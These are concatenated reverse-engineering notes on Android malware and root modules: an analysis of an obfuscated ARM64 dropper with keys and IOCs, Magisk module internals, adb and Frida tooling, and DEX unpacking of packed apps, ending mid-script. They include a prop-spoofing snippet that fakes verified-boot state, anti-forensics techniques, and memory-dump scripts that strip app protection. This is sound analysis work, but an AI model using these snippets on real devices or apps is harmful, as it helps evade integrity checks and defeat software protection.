### Pitfall: /proc/PID/mem I/O error
When process is in kernel wait state (nanosleep, do_wait), `/proc/PID/mem` returns I/O error. Use `process_vm_readv` instead, or keep process in userspace busy-wait.

### Pitfall: dd skip calculation
`dd bs=SIZE skip=ADDR` skips ADDR*SIZE bytes, not ADDR bytes. Use `skip=$((ADDR/BS))` or `iflag=skip_bytes`.

## XOR String Decryption

Common pattern: `XOR 0xd5` single-byte key for path strings. Find by checking encrypted byte at known path positions (e.g., `/` = 0x2F, XOR 0xd5 = 0xFA).

## Gzip Nesting

Self-extracting shell scripts nest gzip streams:
```
Line N: shell code that reads Line N+1 and pipes through gzip -c -d
Line N+1: gzip(stream1(gzip(stream2(gzip(final_payload)))))
```
Extract with: `sed -n 'N+1,$p' < file | gzip -c -d > output`

## Key Values for RWX Segment

Static keys stored at known offsets in RWX segment (relative to vaddr 0x320000):
- 0x327df0: key1 (0x966f9555)
- 0x327df4: key2 (0x73debafb)
- 0x327df8: key3 (0x773adda7)
- 0x327e50: init_key (0xfd625e01)
- 0x327d84-0x327da8: rotation keys for key derivation chain
- 0x327d00-0x327d48: subkey block (18 x uint32)

## Network IOCs

- License server: 10.4.150.125:34112 (SSH-like protocol)
- Driver connection: 10.4.150.12:49300
- Verification: w.t3yanzheng.com (HTTP POST with encrypted card-key)
- License heartbeat: 10.4.150.12:50080 (HTTP GET)

<!-- from android-root-module-analysis.md -->
# Android Magisk Module 分析

## 触发条件

分析 Magisk / KernelSU / APatch 模块 ZIP/仓库时。特征：
- `module.prop` (模块元数据)
- `post-fs-data.sh` / `service.sh` (开机脚本)
- `customize.sh` (安装器，Magisk API)
- `bin/` 下含 ELF 二进制（arm64-v8a/x86_64）
- 路径含 `tricky_store`, `magisk`, `apatch`, `kernelsu`

---

## 快速识别

```
grep_prop id "$TMPDIR/module.prop"         # 模块 ID
grep_prop name "$TMPDIR/module.prop"       # 显示名
grep_prop versionCode "$TMPDIR/module.prop" # 版本码
```

判断 root 管理器：
```
post-fs-data.sh 检测顺序：
  [ -n "$APATCH" ] → APatch
  [ -n "$KSU" ]   → KernelSU  
  [ -n "$MAGISK_VER_CODE" ] → Magisk
```

---

## 分析流程

### 1. 文件结构映射

标准模块：
```
├── module.prop          # 核心元数据
├── customize.sh         # 安装入口（Magisk API）
├── service.sh           # 守护启动
├── post-fs-data.sh      # 早期启动（root 管理器检测、模块隐藏）
├── prop.sh              # 属性伪装（可选）
├── action.sh            # WebUI 入口（可选）
├── uninstall.sh         # 卸载清理
├── bin/                 # ELF 二进制（按 ABI 分目录）
├── common/              # 共享资源（证书、服务端）
├── webui/               # Vue/React 前端
└── metadata/            # 附加数据
```

### 2. module.prop 解析

```bash
id=TA_enhanced                       # 模块 ID（文件系统路径名）
name=Tricky Addon Enhanced           # 显示名
version=v5.53.1                      # 版本
versionCode=50058                    # 版本码（数字）
author=EngineX0                       # 作者
description=Enhanced TrickyStore...  # 描述
updateJson=https://...               # 自动更新
banner=banner.png                    # 横幅图
```

### 3. customize.sh 分析重点

1. **root 管理器检测** — 通过环境变量 `$APATCH`, `$KSU`, `$MAGISK_VER_CODE`
2. **冲突模块检测** — 遍历 `/data/adb/modules/` 删除竞争模块
3. **键箱/密钥获取** — 从远程下载并安装敏感数据
4. **二进制验证** — 检查 ELF 是否能在设备运行
5. **区域信息快照** — 捕获 `ro.boot.hwc` 等设备区分信息

### 4. service.sh 分析重点

1. **模块自隐藏** — Magisk 用点前缀隐藏（`.TA_enhanced`）
2. **二进制启动** — 后台 daemon 启动
3. **键箱获取重试** — 启动时指数退避重试获取远程 keybox
4. **rc 文件分发** — 二进制/库文件拷贝到持久路径
5. **符号链接管理** — 挂载 WebUI、action 等

### 5. post-fs-data.sh 分析重点

1. **TrickyStore 存在性检测** — 核心依赖缺失则自删
2. **rc 文件清理** — 旧会话残留清理
3. **root 管理器持久化** — 写入 manager.sh 供 service.sh 使用
4. **热安装触发** — hotinstall.sh 被调用 post-fs-data + service

---

## 常见安全风险模式

### 高级持续威胁 (Root 模块场景)

| 模式 | 文件 | 风险 | 分析要点 |
|------|------|------|---------|
| 进程伪装 | `rust/src/platform/process.rs` | 反取证 | `prctl(PR_SET_NAME)` + `/proc/self/mem` 覆写 |
| 模块自隐藏 | `service.sh:27-43` | 躲避检测 | 点前缀复制 + 删除原始 module.prop |
| 竞争清除 | `customize.sh:55-76` | 损害用户环境 | `rm -rf` 不经确认直接删除 |
| 远程键箱 | `keybox/sources.rs` | 中间人 | HTTPS 获取但源可控 |
| WebUI 冲突扫描 | `customize.sh:70-76` | 竞争排除 | 扫描特定包名并清除 |
| 服务停止 | `prop.sh:65-67` | 影响系统功能 | 主动停止第三方服务 |

### 敏感 API 使用

- `setprop` / `resetprop` — 属性伪装
- `pm` (package manager) — 包安装/卸载/路径查询
- `killall` / `am force-stop` — 进程终止
- `pm path` — 包路径解析
- `magisk --denylist ls` — 获取 denylist
- `am start ... -e` — 启动 Activity 传参

---

## Rust Daemon 架构模式

现代高级 Magisk 模块常用 Rust daemon 替代 shell 脚本：

```
单进程 Rust daemon
├── epoll 事件循环（signal + inotify + timer）
├── 后台任务调度（keybox/secpatch/status/health/automation）
├── 配置热重载（inotify 监听 config.toml 变化）
├── 进程伪装（kworker 名）
└── 熔断器模式（指数退避重启）
```

**优势**：CPU 占用极低、可维护性强、反编译困难（Rust → 汇编）

**分析入口**：
1. `main.rs` — CLI 解析 + 伪装入口
2. `daemon/mod.rs` — epoll 循环主逻辑
3. `daemon/tasks.rs` — 后台任务实现
4. `keybox/mod.rs` — 键箱获取逻辑
5. `security_patch/mod.rs` — 安全补丁隐藏

---

## 关键箱 (Keybox) 分析

Android 认证机制中的重要组件：

| 文件 | 功能 | 分析重点 |
|------|------|---------|
| `keybox/sources.rs` | 远程获取 | URL、编码方式（Base64/Hex/AES） |
| `keybox/validate.rs` | 证书链验证 | 内嵌根证书、吊销状态数据库 |
| `keybox/generate.rs` | 本地生成 | 算法选择（ECDSA P-256, RSA-2048） |
| `keybox/roots/*.pem` | 根证书 | Google/AOSP/Knox 等 |
| `keybox/roots/status.json` | 吊销列表 | 在线 + 离线混合验证 |

验证流程：
1. 下载 Base64/Hex 编码的 keybox XML
2. 解码后解析 XML 结构
3. 验证证书链（内置根证书）
4. 检查吊销状态（在线检查 + 嵌入式缓存）
5. 安装到 `/data/adb/tricky_store/keybox.xml`

---

## 完整性绕过模式

### Security Patch 日期伪造

```
三种变体识别：
- James Fork → devconfig.toml [deviceProps] securityPatch
- TEESimulator / Standard → security_patch.txt
- Legacy → resetprop 直接设置

目标日期来源：
- Google Pixel 公告 https://source.android.com/docs/security/bulletin
- 自动同步最新日期
```

### VBHash 伪造

```sh
# prop.sh — 15+ 属性伪装
check_reset_prop "ro.boot.vbmeta.device_state" "locked"
check_reset_prop "ro.boot.verifiedbootstate" "green"
check_reset_prop "ro.boot.flash.locked" "1"
check_reset_prop "ro.debuggable" "0"
check_reset_prop "ro.secure" "1"
check_reset_prop "ro.build.type" "user"
check_reset_prop "ro.build.tags" "release-keys"
# MIUI/Realme 特殊属性
check_reset_prop "ro.secureboot.lockstate" "locked"
check_reset_prop "ro.boot.realmebootstate" "green"
```

### LineageOS 身份隐藏

```sh
# 移除 product name 的 lineage_ 前缀
# 替换 vendor camera packagelist
# 停止 lineage_health 服务
# 删除 init.svc.vendor.lineage_health
```

---

## 模块隐藏与反分析

### 隐藏层级

1. **简单**：点前缀目录名（.MAGISK_MODULE）
2. **中级**：删除 module.prop（Magisk 管理器不可见）
3. **高级**：
   - 二进制进程伪装为内核线程
   - inotify 实时检测分析工具
   - 健康监控 + 熔断器自动重启
   - 冲突检测 + 自动清除竞争模块

### 反取证技巧

- `prctl(PR_SET_NAME, "kworker/0:2")` — 进程名伪装
- `/proc/self/mem` 覆写 cmdline — 移除可执行文件路径
- inotify 监控分析工具的文件访问
- 二进制不存储在模块目录（重新构建路径）
- 所有外部通信走 HTTPS

---

## 防御性自保

### 自删机制

```sh
# post-fs-data.sh — TrickyStore 缺失时自删
if [ ! -d "$TS" ] || [ -f "$TS/remove" ]; then
    mkdir -p "/data/adb/modules/TA_enhanced"
    touch "/data/adb/modules/TA_enhanced/remove"
    # 或 touch "$MODPATH/remove"
fi
```

### 健康监控熔断器

```
Closed (正常)
  → 进程消失 → grace_period 内不管
  → 超时 → killall + service.sh 重启
  → restarts >= max_restarts → Open (指数退避)
  → 退避超时 → HalfOpen → 探针
  → 恢复成功 → Closed
  → 恢复失败 → Open (backoff *= 2)
```

---

## 分析工具链

```bash
# 1. 模块结构检查
file bin/arm64-v8a/ta-enhanced        # ELF 头检查
readelf -S bin/arm64-v8a/ta-enhanced  # 节表

# 2. 脚本逻辑检查
shellcheck customize.sh               # 脚本错误
grep -n "rm -rf" customize.sh         # 查找删除操作
grep -n "curl\|wget" customize.sh     # 查找网络请求

# 3. 配置检查
cat update.json                       # 更新 URL
cat module.prop                       # 模块 ID

# 4. 二进制反汇编（需要 IDA/Ghidra）
# 或直接 readelf 看符号
readelf -s bin/x86_64/ta-enhanced | grep -iE "|__aeabi|JNI|Java_"

# 5. 键箱证书检查
openssl x509 -in rust/src/keybox/roots/google.pem -text -noout
```

---

## 案例参考

| 项目 | 特点 | 技术栈 |
|------|------|--------|
| Tricky Addon Enhanced | 全能型 addon | Rust daemon + epoll |
| Tricky Addon Updated Target List | 简单版 addon | Shell 脚本 |
| KOW Keybox | 单纯键箱 | Bare keybox.xml |
| Yurikey | 在线键箱服务 | GitHub raw |

<!-- from android-shellcode-anti-analysis.md -->
# Android ARM64 Shellcode Anti-Analysis & Card-Key Protection

## Case Study: NBG.sh (Telegram @xsnbyyds)

Multi-layer obfuscated Android ARM64 dropper distributing card-key protected tools.

### Structure

```
NBG.sh (3.1MB)
├─ Lines 1-6: Comments + find/rm (deletes 32-char hex filenames in /data/)
├─ Line 7: Shell dropper (root check, random path, chmod 123, 0.5s self-delete)
└─ Line 8+: 3-layer gzip nesting
     └─ Layer 1: Shell code copy + gzip
          └─ Layer 2: Shell code copy + gzip
               └─ Layer 3: ELF64 AArch64 Android binary (4.23 MB)
```

### ELF Binary Analysis

| Property | Value |
|----------|-------|
| Format | ELF64 ET_DYN (PIE), stripped |
| Architecture | AArch64 (ARM64) |
| Interpreter | `/system/bin/linker64` (Android) |
| Entry point | 0x320050 (inside RWX segment) |
| RWX segment | 0x320000, 1.2 MB |

### RWX Segment Layout

```
0x320000-0x330000 (64KB)  → Stage 1 shellcode (plaintext ARM64)
  ├─ 0x320050: Entry point (register save, stack frame)
  ├─ 0x320094: Flag check + anti-analysis chain
  ├─ 0x3231b0: Decryption loop (custom stream cipher, 24-byte blocks)
  ├─ 0x3268e4: Register restore + ret
  ├─ 0x326934: Exit function (mov w10, #errcode; b 0x326934)
  ├─ 0x3269b4: Cache flush (dc cvau / ic ivau / dsb ish / isb)
  └─ 0x326a18: Key derivation function

0x330000-0x44e7f0 (1.17MB) → Stage 2 encrypted payload (entropy 8.00)
```

### Anti-Analysis Techniques

#### 1. Direct Syscalls (bypass all libc hooks)

All /proc file operations use `svc #0` directly:
- openat (56), read (63), close (57), writev (66), mprotect (226), exit_group (94)

**Implication**: Frida `Interceptor.attach` on libc functions catches NOTHING.

#### 2. /proc File Scanning

| File | Detection Target |
|------|-----------------|
| /proc/self/maps | "frida", "gum", "gadget" |
| /proc/self/smaps | Same strings |
| /proc/self/status | TracerPid != 0 |
| /proc/self/fd/ | frida-agent file descriptors |
| /proc/net/unix | frida unix sockets |
| /proc/cpuinfo | Emulator detection |
| /proc/self/auxv | Analysis environment |
| /proc/uptime | Timing analysis |

String comparison is character-by-character against immediate values in CMP instructions:
- `cmp w5, #0x66` (f), `cmp w5, #0x72` (r), `cmp w5, #0x69` (i), etc.

#### 3. Integrity Hash Check

At 0x3268cc: `cmp w16, w17; b.eq #0x3268e4`

Computes hash of shellcode data using mul/eor/ror/madd chain with keys from RWX segment. If ANY byte of shellcode is modified → hash mismatch → exit.

#### 4. Anti-Tampering Exit Function

50+ conditional branches all target 0x326934 (exit function). Exit function writes "NBG_EXIT:XX" to stderr then calls exit_group(0).

### Decryption Algorithm

Custom stream cipher processing 24-byte (0x18) blocks:

```
State variables: w10, w11, w20, w21, w26 (initialized from RWX key material)
Keys: Stored at 0x327d00-0x327e60 in RWX segment

Per-byte derivation:
  w27 = (w26 * 3 + byte_offset) * 8 + byte_index
  w5 = w27 * w10 XOR w21 XOR (w27/3 * w11) XOR 0x9e3779b9
  w8 = chain of XOR+ROR with keys from 0x327e50, 0x327d84, 0x327dbc, ...
  w5 = w5 XOR w8 (after xorshift mixing)
  output_byte = input_byte XOR (w5 + w27/256) XOR w20
  w20 = rotate(w20 XOR output_byte XOR w27, 3) + 0x3d

After block: copy buffer → original location, cache flush, mprotect(RX)
```

Key constants:
- 0x9e3779b9 (golden ratio hash constant)
- 0x85ebca6b, 0x3c6ef372 (additional mixing constants)
- Keys at 0x327df0=0x966f9555, 0x327df4=0x73debafb, 0x327df8=0x773adda7

**Problem**: State variables (w10, w11, w20, w21) are computed at runtime from earlier function calls. Cannot fully replicate statically.

### Card-Key (卡密) Protection

After shellcode completes and returns, the binary's main code:
1. Prints "初始化授权组件 ... OK"
2. Prints "读取本地授权 ... NONE"
3. Prompts "卡密Key > "
4. Validates key → if valid, decrypts stage 2 payload
5. If invalid → "读取授权码失败" → exit(1)

**The encrypted payload only decrypts with a valid card-key.** Without it, analysis hits a dead end at the encryption layer.

### Bypass Attempts & Results

| Approach | Result | Why |
|----------|--------|-----|
| NOP all conditional branches (202) | Process exits, no decryption | Breaks control flow needed by decryption loop |
| Corrupt /proc path strings (XOR 0xfa→0xaf) | Process exits | openat failure treated as anomaly → exit |
| Patch exit function → register restore | Infinite loop | b (not bl) to exit, LR points back to caller |
| Patch integrity check (b.eq→b) + NOP char checks | Process exits | Other detection paths still trigger |
| Rename frida-server to fs-helper | Still detected | frida-agent-64.so injected into target maps |
| Memory.patchCode at runtime | Works for individual patches | Too many detection paths to patch all |
| Frida spawn + pre-patch before resume | Process exits | Anti-Frida detection runs in shellcode, not libc |

### Working Approaches (for this class of binary)

1. **Static analysis of shellcode logic** (this session) — Full disassembly of anti-analysis, decryption algorithm, key locations
2. **ptrace-based syscall interception** — Intercept openat to redirect /proc reads to clean files (requires C cross-compiler or static ARM64 binary)
3. **Custom frida-agent without "frida" string** — Compile from source with renamed agent
4. **Card-key acquisition** — Social engineering / purchasing the tool license
5. **Emulated execution** — QEMU user-mode emulation with controlled /proc filesystem

### Key Pattern: XOR 0xd5 String Encryption

Strings are encrypted with single-byte XOR 0xd5:
```python
decrypted = bytes(b ^ 0xd5 for b in encrypted_bytes)
```

Found at RWX segment offsets 0x327514+ (paths), 0x327728 ("NBG_EXIT:XX").

<!-- from android-tools.md -->
# Android 逆向工具安装与 CLI 参考

> 移动端分析 Agent 的 Android 工具链参考。每个工具包含安装方法、常用命令和典型分析场景。

| 当...时 | 使用本节 |
|---------|---------|
| 需要安装 Android 逆向工具 | §1 工具概览 |
| 使用 apktool 解包 | §2 apktool |
| 使用 jadx 反编译 | §3 jadx |
| 使用 adb 操作设备 | §4 adb |
| 使用 Frida 动态分析 | §5 Frida |

## 工具概览

| 工具 | 用途 | 定位 |
|------|------|------|
| apktool | APK 解包 + 反汇编（DEX → smali） | **解包+反汇编** |
| jadx | DEX → Java 反编译 | **反编译** |
| adb | Android Debug Bridge | **设备通信** |

> **术语区分**: apktool = 解包 + 反汇编（输出 smali 字节码），jadx = 反编译（输出 Java 源码）。两者互补，不是替代关系。

---

## apktool — APK 解包与反汇编

### 安装

```bash
# macOS
brew install apktool

# Linux
# 从 https://bitbucket.org/iBotPeaches/apktool/downloads/ 下载 jar
sudo wget https://bitbucket.org/iBotPeaches/apktool/downloads/apktool_2.9.3.jar -O /usr/local/bin/apktool.jar
echo '#!/bin/bash\njava -jar /usr/local/bin/apktool.jar "$@"' | sudo tee /usr/local/bin/apktool
sudo chmod +x /usr/local/bin/apktool

# Windows
# 下载 apktool.jar + apktool.bat，放入 PATH 目录
```

### 常用命令

```bash
# 解包 + 反汇编（DEX → smali）
apktool d target.apk -o output_dir

# 解包（不反汇编，仅提取资源）
apktool d -s target.apk -o output_dir

# 重打包
apktool b output_dir -o repackaged.apk

# 解包指定 framework
apktool d target.apk -o output_dir -t framework_tag
```

### 输出结构

```
output_dir/
├── AndroidManifest.xml    # 解码后的清单文件（可读 XML）
├── apktool.yml            # apktool 元数据
├── assets/                # 原始 assets（WebView 资源等）
├── lib/                   # native 库（.so 文件，按架构分子目录）
│   ├── arm64-v8a/
│   ├── armeabi-v7a/
│   └── x86_64/
├── original/              # 原始签名信息
├── res/                   # 解码后的资源文件
└── smali*/                # 反汇编输出（smali 字节码）
    ├── smali/             # classes.dex → smali
    ├── smali_classes2/    # classes2.dex → smali
    └── ...
```

### 典型分析场景

| 场景 | 命令 |
|------|------|
| 初次分析 APK | `apktool d app.apk -o app_unpacked` |
| 混淆严重时精读 smali | `apktool d app.apk -o app_smali`，然后在 smali 目录搜索 |
| 修改资源后重打包 | `apktool b app_unpacked -o new.apk` |

---

## jadx — DEX 反编译器

### 安装

```bash
# macOS
brew install jadx

# Linux
# 从 https://github.com/skylot/jadx/releases 下载最新版
wget https://github.com/skylot/jadx/releases/download/v1.5.1/jadx-1.5.1.zip
unzip jadx-1.5.1.zip -d ~/tools/jadx

# Windows
# 下载 jadx zip，解压，将 bin/ 加入 PATH
```

### 常用命令

```bash
# 反编译为 Java 源码
jadx -d output_dir target.apk

# 反编译指定 DEX
jadx -d output_dir classes.dex

# 启用反混淆
jadx -d output_dir --deobf target.apk

# 输出 JSON 格式（结构化，适合自动化解析）
jadx -d output_dir --json target.apk

# 指定线程数（大 APK 加速）
jadx -d output_dir -j 4 target.apk
```

### 反编译输出结构

```
output_dir/
├── resources/          # 资源文件
└── sources/            # Java 源码（按包名组织）
    └── com/example/app/
        ├── MainActivity.java
        └── ...
```

### 典型分析场景

| 场景 | 命令 |
|------|------|
| 快速获取可读 Java 源码 | `jadx -d java_src app.apk` |
| 混淆 APK 反编译 | `jadx -d java_src --deobf app.apk` |
| 仅需确认类结构 | `jadx -d java_src app.apk` → 搜索 `extends`/`implements` |

---

## adb — Android Debug Bridge

### 安装

```bash
# macOS（通过 Android SDK Platform Tools）
brew install android-platform-tools

# Linux
# 下载 https://developer.android.com/studio/releases/platform-tools
# 或通过 apt: sudo apt install adb

# Windows
# 下载 Android SDK Platform Tools，加入 PATH
```

### 常用命令

```bash
# 设备管理
adb devices                    # 列出已连接设备
adb devices -l                 # 详细信息（含型号）

# 文件操作
adb push local_file /data/local/tmp/    # 推送文件到设备
adb pull /data/local/tmp/file .         # 从设备拉取文件

# Shell
adb shell ls /data/local/tmp/           # 在设备上执行命令
adb shell pm list packages              # 列出已安装包
adb shell pm path com.example.app       # 获取 APK 安装路径
adb shell dumpsys package com.example.app  # 查看包信息（权限、组件等）

# 端口转发（用于 Frida）
adb forward tcp:6655 tcp:6656           # 主机 6655 → 设备 6656
adb forward --list                       # 查看转发规则
adb forward --remove tcp:6655            # 移除转发

# 安装/卸载
adb install app.apk                      # 安装 APK
adb install -r app.apk                   # 覆盖安装
adb uninstall com.example.app            # 卸载

# 日志
adb logcat                               # 实时日志
adb logcat -s TAG                        # 过滤 TAG
adb logcat | grep -i frida               # 过滤 Frida 相关日志
```

### 典型分析场景

| 场景 | 命令组合 |
|------|---------|
| 提取已安装 APK | `adb shell pm path com.app` → `adb pull /path/base.apk .` |
| 端口转发 + Frida | `adb forward tcp:6655 tcp:6656` → 主机端连接 |
| 检查设备架构 | `adb shell getprop ro.product.cpu.abi` |
| 查看应用数据目录 | `adb shell run-as com.example.app ls` |

<!-- from android-ui-automation.md -->
# Android UI 自动化经验

> 通过 adb + uiautomator 实现非视觉的 Android GUI 操作。
> 适用于：在模拟器/真机上输入文本、点击按钮、滚动页面。

---

## adb shell input keyevent — 数字键映射表

**必须使用 keyevent 而非 `input text` 输入数字**（见下方陷阱）。

| 数字 | KeyEvent 常量 | 数值 |
|------|--------------|------|
| 0 | KEYCODE_0 | 7 |
| 1 | KEYCODE_1 | 8 |
| 2 | KEYCODE_2 | 9 |
| 3 | KEYCODE_3 | 10 |
| 4 | KEYCODE_4 | 11 |
| 5 | KEYCODE_5 | 12 |
| 6 | KEYCODE_6 | 13 |
| 7 | KEYCODE_7 | 14 |
| 8 | KEYCODE_8 | 15 |
| 9 | KEYCODE_9 | 16 |

### 使用示例

```bash
# 输入 "395926"（逐字发送）
adb shell input keyevent 10  # 3
adb shell input keyevent 16  # 9
adb shell input keyevent 12  # 5
adb shell input keyevent 16  # 9
adb shell input keyevent 9   # 2
adb shell input keyevent 13  # 6
```

---

## adb shell input text 的换行陷阱

**问题**：`adb shell input text "42"` 实际输入 `42\n`（自动追加换行符）。

**影响**：如果目标 app 对输入做 `Integer.parseInt()`，会抛出 `NumberFormatException: For input string: "42\n"`。

**解决方案**：用 `input keyevent` 逐字输入，而非 `input text`。

```bash
# ❌ 错误：会追加换行
adb shell input text "42"

# ✅ 正确：逐字输入
adb shell input keyevent 11  # 4
adb shell input keyevent 9   # 2
```

---

## uiautomator dump + 坐标点击流程

### 标准操作流程

```bash
# 1. 导出当前 UI 层级
adb shell uiautomator dump /sdcard/ui.xml
adb pull /sdcard/ui.xml

# 2. 解析 UI XML，找到目标控件的 bounds 和属性
# bounds 格式: [left,top][right,bottom]
# 中心点: x = (left+right)/2, y = (top+bottom)/2

# 3. 点击目标控件
adb shell input tap <x> <y>
```

### 快速解析 UI XML（Python 一行）

```bash
python -c "
import xml.etree.ElementTree as ET
tree = ET.parse('ui.xml')
for node in tree.getroot().iter():
    text = node.get('text', '')
    clickable = node.get('clickable', '')
    bounds = node.get('bounds', '')
    rid = node.get('resource-id', '')
    if text or clickable == 'true':
        print(f'text=\"{text}\" | rid={rid} | click={clickable} | bounds={bounds}')
"
```

---

## ScrollView 中控件不可见的处理

**问题**：`uiautomator dump` 只导出当前可见区域的控件。如果按钮在 ScrollView 中且被滚动到屏幕外，dump 中不会出现该按钮。

**解决**：

```bash
# 1. 先 dump 当前可见区域，找到可滚动容器
# 2. 向下滑动
adb shell input swipe <x> <y1> <x> <y2> <duration_ms>
# 例: 从 (1280, 1000) 滑到 (1280, 400)
adb shell input swipe 1280 1000 1280 400 300

# 3. 重新 dump，检查是否有新控件出现
adb shell uiautomator dump /sdcard/ui2.xml
adb pull /sdcard/ui2.xml

# 4. 找到目标控件后点击
```

---

## 权限弹窗处理

Android 6.0+ 的 app 首次启动可能出现权限请求弹窗（permission controller），需要在操作 app 之前先处理：

```bash
# 1. dump UI 检查是否有权限弹窗
#    弹窗特征: package="com.android.permissioncontroller"
# 2. 点击"继续"或"允许"按钮
# 3. 如果有"专为旧版 Android 打造"的警告弹窗，点击"确定"
# 4. 处理完毕后重新 dump 确认进入 app 主界面
```

---

## 清除输入框

```bash
# 方法 1：长按 → 全选 → 删除（适用于有内容的 EditText）
adb shell input keyevent KEYCODE_MOVE_END
adb shell input keyevent --longpress DEL  # 可能需要多次
adb shell input keyevent DEL

# 方法 2：重启 app（最可靠）
adb shell am force-stop <package>
adb shell am start -n <package>/<activity>
```

<!-- from android-unpacking.md -->
# Android 加固识别与脱壳

> 常见加固方案识别特征 + Frida 内存 dump DEX 的 3 种策略 + 验证步骤。

| 当...时 | 使用本节 |
|---------|---------|
| 需要识别应用是否加固 | §1 常见加固识别特征 |
| 需要选择脱壳策略 | §2 脱壳策略选择 |
| 需要 Frida dump DEX | §3 Frida 内存 dump |
| 需要验证脱壳完整性 | §4 验证步骤 |

## 常见加固识别特征

### AndroidManifest.xml 特征

| 加固方案 | 特征 |
|---------|------|
| **梆梆加固** | `com.secneo.apkwrapper`（Application 类名）+ `libsecexe.so` / `libsecmain.so` |
| **360 加固** | `com.stub.StubApp`（Application 类名）+ `libjiagu.so` / `libjiagu_art.so` |
| **腾讯乐固** | `com.tencent.StubShell.TxAppEntry`（Application 类名）+ `libshell-super.2019.so` / `libshella-2.10.5.1.so` |
| **爱加密** | `com.ijiami.ijmip`（Application 类名）+ `libijiami.so` |
| **网易易盾** | `com.netease.nis.bugrpt.CrashHandler` + `libnesec.so` |
| **百度加固** | `com.baidu.protect.Interceptor` + `libbaiduprotect.so` |
| **阿里聚安全** | `com.alibaba.wireless.security.open.*` + `libmobisec.so` |
| **腾讯御安全** | `com.tencent.bugly.crashreport.CrashReport` + `libtup.so` |
| **梆梆企业版** | `com.secneo.guard.NeoGuardApplication` + `libneoguard-core.so` |

### 通用判断方法

```bash
# 1. 解包 APK
apktool d app.apk -o unpacked/

# 2. 检查 Application 类名
grep -i "application" unpacked/AndroidManifest.xml | head -5

# 3. 检查 lib/ 目录
ls -la unpacked/lib/*/ | grep -v "^d"

# 4. 检查 classes.dex 大小
# 加固 APK 通常只有一个很小的 classes.dex（壳代码），原始 DEX 被加密存储
ls -la unpacked/classes.dex
```

---

## 脱壳方法论

### 策略 1：maps 扫描（推荐）

**原理**：扫描 `/proc/<pid>/maps` 中的 DEX 文件映射，直接从内存读取。

**优点**：稳定，不依赖 Java Bridge。**缺点**：可能漏掉未被 mmap 映射的 DEX。

```
1. 读取 /proc/<pid>/maps
2. 查找包含 "dex" 或 ".odex" 或 ".vdex" 的内存区域
3. 读取每块区域的前 8 字节，检查 DEX magic（"dex\n035\0" 或 "dex\n036\0" 等）
4. 读取 DEX header 中的 file_size 字段
5. 从基址读取完整 DEX 数据
6. 保存到文件
```

### 策略 2：全量扫描

**原理**：扫描进程全部可读内存区域，逐块搜索 DEX magic。

**优点**：最全面，能找到所有 DEX。**缺点**：耗时较长（大进程可能需要 30-60 秒）。

```
1. Process.enumerateRanges('r--')  获取所有可读内存区域
2. 对每个区域执行 Memory.scan 搜索 DEX magic: "64 65 78 0a"（"dex\n"）
3. 对每个匹配地址读取 DEX header，验证完整性
4. 读取完整 DEX 数据并保存
```

### 策略 3：ClassLoader 枚举

**原理**：通过 Java Bridge 枚举 ClassLoader 加载的所有 DEX。

**优点**：精确，直接对应 ClassLoader 的 DEX。**缺点**：依赖 Java Bridge（frida 17.x Python SDK 需 Compiler 编译）。

```javascript
Java.perform(function() {
    // 获取当前应用的 ClassLoader
    var app = Java.use("android.app.ActivityThread").currentApplication();
    var classLoader = app.getClassLoader();

    // 通过反射获取 DexPathList
    var pathList = Java.cast(
        classLoader.loadClass("dalvik.system.BaseDexClassLoader")
            .getDeclaredField("pathList")
            .get(classLoader),
        Java.use("dalvik.system.DexPathList")
    );

    // 遍历 dexElements
    var dexElements = pathList.dexElements.value;
    for (var i = 0; i < dexElements.length; i++) {
        var dexFile = dexElements[i].dexFile.value;
        // 读取 dexFile 的 cookie 获取内存中的 DEX
    }
});
```

---

## 推荐流程

```
1. 识别加固类型（见上表）
2. 启动 frida-server（scripts/manage_frida.py --action start）
3. 启动目标 app（等待加固壳解密 DEX）
4. 使用全量扫描 dump DEX（策略 2，最全面）
5. 验证 dump 结果
```

---

## 验证步骤

### 1. 检查 DEX 文件数量和大小

```bash
ls -la output_dir/*.dex
# 预期：多个 DEX，总大小与原 APK 的 classes*.dex 差异大（脱壳后更大）
```

### 2. 验证 DEX 头部

```bash
# 每个 DEX 应以 "dex\n" 开头
xxd output_dir/classes.dex | head -2
# 00000000: 6465 780a 3337 00...  dex.37.
```

### 3. 使用 jadx 反编译验证

```bash
jadx -d java_src output_dir/classes.dex
# 检查反编译结果中是否有业务代码（不是壳代码）
```

### 4. 检查类数量

```bash
# 使用 dexdump
dexdump -f output_dir/classes.dex | grep "class_def" | wc -l
```

---

## 360 加固 (jiagu) 特殊行为

360 jiagu 不仅加密 DEX，还主动干扰 Frida 的 Java Bridge：

| 症状 | 原因 | 解决 |
|------|------|------|
| `Java` is not defined（脚本 attach 后） | jiagu hook 了 JNI 环境，阻止 Frida 获取 Java VM | 不用 Java Bridge，改用纯 Native 策略 1/2 |
| `device.spawn()` 超时 | jiagu 解包过程耗时长，Frida 等待 app launch 超时 | 用 `adb shell am start` 先启动 app，再 `device.attach(pid)` |
| `Process.enumerateRanges` 脚本加载超时 | jiagu 映射大量内存区域（300+），全量扫描导致 `session.create_script` 超时 | 先 `Process.enumerateModules()` 找 `base.odex`，按已知地址/大小 dump |
| 第三方注入工具 attach 超时 | 第三方 server 不完全兼容 frida spawn/attach 协议 | 换官方 frida-server |
| 云机端口变化 | 云手机 VM 每次重启分配新端口 | 每次分析前 `adb connect` + `adb devices` 确认 |

### jiagu 推荐 dump 流程（不依赖 Java Bridge）

```python
import frida, subprocess, time

# 1. 启动 app（不用 frida spawn）
subprocess.run(["adb", "-s", SERIAL, "shell", "am", "start",
                "-n", "com.example/.MainActivity"])
time.sleep(6)  # 等 jiagu 解包

# 2. 获取 PID
result = subprocess.run(["adb", "-s", SERIAL, "shell", "pidof", "com.example"],
                      capture_output=True, text=True)
pid = int(result.stdout.strip())

# 3. Attach
session = device.attach(pid)

# 4. 用纯 Native JS dump（不依赖 Java.perform）
dump_script = """
// 先枚举模块找到 base.odex
var modules = Process.enumerateModules();
var baseOdex = null;
for (var i = 0; i < modules.length; i++) {
    if (modules[i].name === "base.odex") {
        baseOdex = modules[i];
        break;
    }
}
if (baseOdex) {
    // base.odex 是 OAT 格式，DEX 嵌入其中
    // 读取头部验证 magic
    var hdr = new Uint8Array(baseOdex.base.readByteArray(8));
    // 然后按模块大小 dump 整个 odex
    var CHUNK = 64 * 1024;
    var offset = 0;
    while (offset < baseOdex.size) {
        var toRead = Math.min(CHUNK, baseOdex.size - offset);
        var chunk = baseOdex.base.add(offset).readByteArray(toRead);
        send({type: 'chunk', offset: offset}, chunk);
        offset += toRead;
    }
